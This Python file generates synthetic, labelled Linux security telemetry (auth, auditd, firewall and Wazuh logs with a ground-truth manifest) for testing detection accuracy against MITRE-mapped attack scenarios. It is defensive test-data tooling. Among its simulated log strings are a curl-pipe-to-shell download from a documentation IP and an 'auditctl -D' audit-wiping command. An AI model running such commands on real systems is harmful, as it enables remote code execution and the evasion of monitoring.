"""Deterministic harmless synthetic Linux telemetry generator for Group 01.

Generates realistic multi-source Linux logs (`auth.log`, `auditd.log`, `firewall.log`,
`wazuh_alerts.jsonl`) plus a separate `ground_truth.jsonl` label manifest for
precision/recall evaluation without leaking labels into the raw log lines.

All IPs use RFC 5737 documentation ranges (192.0.2.0/24, 198.51.100.0/24, 203.0.113.0/24)
and RFC 1918 lab addresses (10.10.0.0/16). Zero real credentials or malware.
"""

from __future__ import annotations

from datetime import datetime, timedelta, timezone
import json
from pathlib import Path
import random
from typing import Any

# Scenarios mapped to MITRE ATT&CK techniques
SCENARIOS = (
    "ssh_brute_force",        # T1110.001 / T1110.003
    "sudo_priv_esc",          # T1548.003
    "shadow_access",          # T1003.008
    "cron_persistence",       # T1053.003
    "authorized_keys_backdoor",  # T1098.004
    "suspicious_shell_exec",  # T1059.004 / T1105
    "audit_log_tampering",    # T1070.002
    "port_scan_probe",        # T1046
)


def _iso(dt: datetime) -> str:
    return dt.astimezone(timezone.utc).isoformat(timespec="seconds").replace("+00:00", "Z")


def _hex(text: str) -> str:
    return text.encode("utf-8").hex().upper()


def generate_dataset(
    output_dir: Path,
    *,
    total_events: int = 420,
    seed: int = 2407,
) -> dict[str, Any]:
    """Generate synthetic Linux telemetry files and a separate ground-truth manifest.

    Default seed=2407 (Rocky's Intern ID) ensures reproducible evidence across runs.
    """
    out = Path(output_dir)
    out.mkdir(parents=True, exist_ok=True)
    rng = random.Random(seed)
    base_time = datetime(2026, 12, 19, 8, 0, 0, tzinfo=timezone.utc)

    auth_lines: list[str] = []
    audit_lines: list[str] = []
    fw_lines: list[str] = []
    wazuh_lines: list[str] = []
    ground_truth: list[dict[str, Any]] = []

    hosts = ["web-lnx-01", "app-lnx-02", "db-lnx-03"]
    benign_users = ["alice", "bob", "deploy", "rocky", "ops"]
    benign_ips = [f"10.10.2.{i}" for i in range(10, 30)]
    attacker_ips = [f"203.0.113.{i}" for i in (15, 42, 77, 108)] + ["198.51.100.66"]

    benign_target = int(total_events * 0.70)
    attack_target = total_events - benign_target
    audit_serial = 1000
    t = base_time

    def record_truth(source: str, line_index: int, raw: str, label: str, scenario: str, mitre: str) -> None:
        preview_src = raw
        if source == "wazuh":
            try:
                parsed = json.loads(raw)
                preview_src = parsed.get("full_log") or raw
            except json.JSONDecodeError:
                preview_src = raw
        ground_truth.append(
            {
                "log_source": source,
                "line_index": line_index,
                "label": label,
                "scenario": scenario,
                "mitre_id": mitre,
                "raw_preview": preview_src[:120],
            }
        )

    # 1. Benign baseline traffic (~70%)
    for i in range(benign_target):
        t += timedelta(seconds=rng.randint(1, 5))
        host = rng.choice(hosts)
        user = rng.choice(benign_users)
        src_ip = rng.choice(benign_ips)
        bucket = i % 4

        if bucket == 0:
            pid = rng.randint(1200, 9500)
            if rng.random() < 0.85:
                line = (
                    f"{_iso(t)} {host} sshd[{pid}]: Accepted publickey for {user} "
                    f"from {src_ip} port {rng.randint(40000, 62000)} ssh2"
                )
            else:
                cmd = rng.choice(
                    [
                        "/usr/bin/systemctl status nginx",
                        "/usr/bin/apt-get update",
                        "/usr/bin/df -h",
                        "/usr/bin/journalctl -u sshd -n 20",
                    ]
                )
                line = f"{_iso(t)} {host} sudo[{pid}]: {user} : TTY=pts/0 ; PWD=/home/{user} ; USER=root ; COMMAND={cmd}"
            auth_lines.append(line)
            record_truth("auth", len(auth_lines), line, "benign", "normal_ops", "")

        elif bucket == 1:
            audit_serial += 1
            cmd = rng.choice(["/usr/bin/ls -la /var/www", "/usr/bin/date -u", "/usr/bin/whoami", "/usr/bin/uptime"])
            parts = cmd.split()
            kv_args = " ".join(f'a{idx}="{p}"' for idx, p in enumerate(parts))
            line = (
                f"type=EXECVE msg=audit({t.timestamp():.3f}:{audit_serial}): "
                f"node={host} argc={len(parts)} {kv_args} key=\"normal_exec\""
            )
            audit_lines.append(line)
            record_truth("auditd", len(audit_lines), line, "benign", "normal_ops", "")

        elif bucket == 2:
            dst_port = rng.choice([80, 443, 8080, 53])
            proto = "UDP" if dst_port == 53 else "TCP"
            line = (
                f"{_iso(t)} {host} kernel: [UFW ALLOW] IN=eth0 OUT= SRC={src_ip} "
                f"DST=10.10.1.{rng.randint(5, 25)} LEN=60 PROTO={proto} "
                f"SPT={rng.randint(35000, 65000)} DPT={dst_port}"
            )
            fw_lines.append(line)
            record_truth("firewall", len(fw_lines), line, "benign", "normal_ops", "")

        else:
            doc = {
                "timestamp": _iso(t),
                "id": f"170000.{i}",
                "rule": {
                    "level": 3,
                    "description": "PAM: Login session opened.",
                    "id": "5501",
                    "groups": ["pam", "syslog", "authentication_success"],
                    "mitre": {"id": []},
                },
                "agent": {"id": "001", "name": host, "ip": f"10.10.1.{10 + hosts.index(host)}"},
                "data": {"dstuser": user, "srcip": src_ip},
                "full_log": f"pam_unix(sshd:session): session opened for user {user}",
            }
            line = json.dumps(doc)
            wazuh_lines.append(line)
            record_truth("wazuh", len(wazuh_lines), line, "benign", "normal_ops", "")

    # 2. Attack / incident scenario events (~30%)
    for i in range(attack_target):
        t += timedelta(seconds=rng.randint(1, 3))
        scenario = SCENARIOS[i % len(SCENARIOS)]
        host = rng.choice(hosts)
        att_ip = rng.choice(attacker_ips)

        if scenario == "ssh_brute_force":
            pid = rng.randint(10000, 29000)
            target_user = rng.choice(["admin", "root", "oracle", "postgres", "guest"])
            line = (
                f"{_iso(t)} {host} sshd[{pid}]: Failed password for invalid user {target_user} "
                f"from {att_ip} port {rng.randint(41000, 60000)} ssh2"
            )
            auth_lines.append(line)
            record_truth("auth", len(auth_lines), line, "malicious", scenario, "T1110.001")

        elif scenario == "sudo_priv_esc":
            audit_serial += 1
            if i % 2 == 0:
                line = (
                    f"{_iso(t)} {host} sudo[{rng.randint(10000, 20000)}]: intern : "
                    "3 incorrect password attempts ; TTY=pts/1 ; PWD=/tmp ; USER=root ; COMMAND=/usr/sbin/visudo"
                )
                auth_lines.append(line)
                record_truth("auth", len(auth_lines), line, "malicious", scenario, "T1548.003")
            else:
                line = (
                    f"type=PATH msg=audit({t.timestamp():.3f}:{audit_serial}): "
                    f"node={host} item=0 name=\"/etc/sudoers\" mode=0100440 uid=1001 key=\"sudoers_mod\""
                )
                audit_lines.append(line)
                record_truth("auditd", len(audit_lines), line, "malicious", scenario, "T1548.003")

        elif scenario == "shadow_access":
            audit_serial += 1
            line = (
                f"type=PATH msg=audit({t.timestamp():.3f}:{audit_serial}): "
                f"node={host} item=0 name=\"/etc/shadow\" mode=0100640 uid=1002 key=\"shadow_access\""
            )
            audit_lines.append(line)
            record_truth("auditd", len(audit_lines), line, "malicious", scenario, "T1003.008")

        elif scenario == "cron_persistence":
            audit_serial += 1
            line = (
                f"type=PATH msg=audit({t.timestamp():.3f}:{audit_serial}): "
                f"node={host} item=0 name=\"/etc/crontab\" mode=0100644 uid=1001 key=\"cron_mod\""
            )
            audit_lines.append(line)
            record_truth("auditd", len(audit_lines), line, "malicious", scenario, "T1053.003")

        elif scenario == "authorized_keys_backdoor":
            audit_serial += 1
            line = (
                f"type=PATH msg=audit({t.timestamp():.3f}:{audit_serial}): "
                f"node={host} item=0 name=\"/root/.ssh/authorized_keys\" mode=0100600 uid=1001 key=\"ssh_keys_mod\""
            )
            audit_lines.append(line)
            record_truth("auditd", len(audit_lines), line, "malicious", scenario, "T1098.004")

        elif scenario == "suspicious_shell_exec":
            audit_serial += 1
            raw_cmd = rng.choice(
                [
                    "curl -s http://192.0.2.50/stage.sh | sh",
                    "python3 -c import socket;print('simulated')",
                    "echo c2ltdWxhdGVk | base64 -d",
                ]
            )
            # Encode proctitle in hex just like real Linux auditd
            line = (
                f"type=PROCTITLE msg=audit({t.timestamp():.3f}:{audit_serial}): "
                f"node={host} proctitle={_hex(raw_cmd)} uid=1001 key=\"suspicious_exec\""
            )
            audit_lines.append(line)
            record_truth("auditd", len(audit_lines), line, "malicious", scenario, "T1059.004")

        elif scenario == "audit_log_tampering":
            doc = {
                "timestamp": _iso(t),
                "id": f"179000.{i}",
                "rule": {
                    "level": 13,
                    "description": "Audit log tampering or auditctl disable attempt detected.",
                    "id": "100107",
                    "groups": ["audit", "defense_evasion", "tampering"],
                    "mitre": {"id": ["T1070.002"]},
                },
                "agent": {"id": "001", "name": host, "ip": f"10.10.1.{10 + hosts.index(host)}"},
                "data": {"dstuser": "intern", "srcip": att_ip},
                "full_log": "sudo intern: COMMAND=/usr/sbin/auditctl -D",
            }
            line = json.dumps(doc)
            wazuh_lines.append(line)
            record_truth("wazuh", len(wazuh_lines), line, "malicious", scenario, "T1070.002")

        elif scenario == "port_scan_probe":
            dst_port = rng.choice([22, 3306, 5432, 6379, 9200, 4444])
            line = (
                f"{_iso(t)} {host} kernel: [UFW BLOCK] IN=eth0 OUT= SRC={att_ip} "
                f"DST=10.10.1.{10 + hosts.index(host)} LEN=44 PROTO=TCP "
                f"SPT={rng.randint(30000, 65000)} DPT={dst_port}"
            )
            fw_lines.append(line)
            record_truth("firewall", len(fw_lines), line, "malicious", scenario, "T1046")

    files = {
        "auth": out / "auth.log",
        "auditd": out / "auditd.log",
        "firewall": out / "firewall.log",
        "wazuh": out / "wazuh_alerts.jsonl",
        "ground_truth": out / "ground_truth.jsonl",
    }
    files["auth"].write_text("\n".join(auth_lines) + "\n", encoding="utf-8")
    files["auditd"].write_text("\n".join(audit_lines) + "\n", encoding="utf-8")
    files["firewall"].write_text("\n".join(fw_lines) + "\n", encoding="utf-8")
    files["wazuh"].write_text("\n".join(wazuh_lines) + "\n", encoding="utf-8")
    files["ground_truth"].write_text(
        "\n".join(json.dumps(item) for item in ground_truth) + "\n", encoding="utf-8"
    )

    return {
        "seed": seed,
        "total_events": len(ground_truth),
        "benign_count": benign_target,
        "malicious_count": attack_target,
        "by_source": {
            "auth": len(auth_lines),
            "auditd": len(audit_lines),
            "firewall": len(fw_lines),
            "wazuh": len(wazuh_lines),
        },
        "files": {k: str(v) for k, v in files.items()},
    }
